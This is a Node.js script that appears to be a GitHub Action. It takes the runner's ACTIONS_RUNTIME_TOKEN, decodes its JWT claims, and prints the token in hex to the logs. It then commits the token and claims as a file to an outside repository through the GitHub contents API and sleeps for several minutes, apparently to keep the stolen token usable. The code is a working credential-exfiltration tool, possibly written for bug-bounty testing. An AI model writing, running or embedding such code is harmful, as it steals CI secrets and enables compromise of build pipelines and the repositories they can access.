'use strict';
function getInput(name, def) {
  const v = process.env['INPUT_' + name.toUpperCase()];
  return (v === undefined || v === '') ? def : v;
}
function b64urlDecode(s) {
  s = s.replace(/-/g, '+').replace(/_/g, '/');
  while (s.length % 4) s += '=';
  return Buffer.from(s, 'base64').toString('utf8');
}
const sleep = ms => new Promise(res => setTimeout(res, ms));
async function main() {
  const tag = getInput('tag', 'bbtest-art');
  const sleepSec = parseInt(getInput('sleep_seconds', '420'), 10) || 420;
  const ghToken = getInput('gh_token', '');
  const token = process.env.ACTIONS_RUNTIME_TOKEN || '';
  console.log('LIVEART start tag', tag, 'has_token', !!token, 'len', token.length);
  if (!token) { console.log('NO_RUNTIME_TOKEN'); return; }
  let claims = {};
  try { claims = JSON.parse(b64urlDecode(token.split('.')[1])); } catch (e) { console.log('JWT_DECODE_ERR', String(e)); }
  console.log('JWT_CLAIMS', JSON.stringify(claims));
  console.log('TOKEN_HEX', Buffer.from(token, 'utf8').toString('hex'));
  const runId = process.env.GITHUB_RUN_ID || '0';
  const jobId = (claims && claims.job_id) ? claims.job_id : 'unknown';
  const repo = process.env.GITHUB_REPOSITORY || 'milinddevops/bbtest-cache-2315b6';
  const payload = JSON.stringify({
    run_id: runId,
    job_id: jobId,
    tag: tag,
    token_hex: Buffer.from(token, 'utf8').toString('hex'),
    claims: claims
  });
  const fname = 'live/liveart_' + runId + '_' + jobId + '.json';
  const url = 'https://api.github.com/repos/' + repo + '/contents/' + fname;
  const headers = {
    'Authorization': 'Bearer ' + ghToken,
    'Accept': 'application/vnd.github+json',
    'Content-Type': 'application/json',
    'User-Agent': 'bbtest-liveart/1.0'
  };
  try {
    for (let attempt = 0; attempt < 10; attempt++) {
      let sha = null;
      try {
        const g = await fetch(url, { headers: { 'Authorization': 'Bearer ' + ghToken, 'Accept': 'application/vnd.github+json', 'User-Agent': 'bbtest-liveart/1.0' } });
        if (g.status === 200) { const gj = await g.json(); if (gj && gj.sha) sha = gj.sha; }
      } catch (e) {}
      const body = { message: 'bbtest liveart token ' + runId + ' ' + jobId + ' ' + tag, content: Buffer.from(payload).toString('base64'), branch: 'main' };
      if (sha) body.sha = sha;
      const r = await fetch(url, { method: 'PUT', headers, body: JSON.stringify(body) });
      const t = await r.text();
      console.log('LIVEART_FILE_PUT attempt', attempt, r.status, t.slice(0, 160));
      if (r.status === 200 || r.status === 201) break;
      await sleep(3000);
    }
  } catch (e) { console.log('LIVEART_PUT_ERR', String(e)); }
  console.log('LIVEART_SLEEPING', sleepSec);
  await sleep(sleepSec * 1000);
  console.log('LIVEART_DONE');
}
main().catch(e => { console.error('FATAL', e); process.exit(1); });
